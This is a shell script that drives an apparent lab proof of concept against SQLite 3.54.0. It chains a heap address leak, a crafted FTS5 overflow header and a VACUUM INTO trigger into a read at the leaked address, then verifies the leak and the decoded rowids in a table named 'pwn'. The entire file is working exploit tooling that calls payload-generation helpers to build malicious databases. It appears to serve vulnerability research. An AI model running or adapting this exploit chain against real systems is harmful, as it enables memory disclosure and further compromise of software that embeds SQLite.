#!/bin/sh
# Dynamic-payload lab demo (Linux x86_64, SQLite 3.54.0, XZone model).
# Chain: bytecode() heap leak -> SQL-built LE pointer -> FTS5 overflow header
#        -> Fts5Data.p = runtime leaked address - 14 -> varint read at that
#           address -> decoded rowid in the output DB table pwn.
# Prereqs: $WORK/sim_xz and $WORK/sqlite3_354 (see RAPPORT.md section 1).
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
XZ=$(cd "$HERE/../xzone-exploit" && pwd)
WORK=${WORK:-/tmp/dyn-payload}
SQLITE=${SQLITE:-$WORK/sqlite3_354}
if [ ! -x "$WORK/sim_xz" ] || [ ! -x "$SQLITE" ]; then
  echo "missing $WORK/sim_xz or $SQLITE - build the harness first (RAPPORT.md section 1)" >&2
  exit 1
fi
mkdir -p "$WORK/logs"
cd "$WORK"

# 1. base join DB (CVE-2026-154740): tx (R=77, x cursor) + ty (R=88, K=50 sentinel)
#    the 16-byte header is only a placeholder; gen_dyn.py replaces it at runtime.
VAL=$(python3 -c "print('02'+'03'*49)")
HDR=$(python3 "$XZ/make_fake_leaf.py" "$WORK/fake_leaf.bin" --p 0x5353a0 \
        --delta 0x1122334455 --offset 14 2>/dev/null)
python3 "$XZ/gen_join_payload.py" "$WORK/base_2048.db" --xr 77 --yr 88 --yk 50 \
        --payload-hex "$VAL" --setup-hex "$HDR" --phase 18 --sqlite "$SQLITE" \
        --query "SELECT x.rowid AS r FROM tx('a*') AS x, ty('a*') AS y" >/dev/null

# 2. build the dynamic-payload DB (leak -> ptr -> pdyn; trigger runs the join)
python3 "$HERE/gen_dyn.py" "$WORK/base_2048.db" "$WORK/dyn.db"

# 3. VACUUM main INTO (READONLY, same path as backupd) under the XZone model
rm -f "$WORK/dyn_out.db"
set +e
"$WORK/sim_xz" run "$WORK/dyn.db" "$WORK/dyn_out.db" 2>"$WORK/logs/dyn.err" \
  | tee "$WORK/logs/dyn.out"
rc=$?
set -e
echo "sim_xz exit=$rc"
grep -m1 XZOVERFLOW "$WORK/logs/dyn.err" | sed "s/ out\.p=.*src_head=/ ... src_head=/" || true

# 4. check the output DB: leak + decoded rowid
python3 - "$WORK/dyn_out.db" <<'EOF'
import sqlite3, sys
from collections import Counter
con = sqlite3.connect(sys.argv[1]); con.execute("PRAGMA writable_schema=ON")
leak = con.execute("SELECT v FROM lp").fetchone()[0]
addr = int(leak.split(":")[1], 16)
rows = Counter(str(r[0]) for r in con.execute("SELECT * FROM pwn").fetchall())
print("leak         =", leak, "(heap Fts5Table* vtab address)")
print("pdyn hdr p   = 0x%X (leak - 14)" % (addr - 14))
print("pwn rowids   =", rows.most_common(4))
first, second = "row:2147483393", "row:%d" % (2147483393 + 0x60)
assert rows.get(second) == 266 and rows.get(first) == 266, rows
print("OK: rowid %d = 2147483393 + 0x60 (varint read at the leaked address, byte 0x60 = low byte of &fts5Mod)" % (2147483393 + 0x60))
EOF
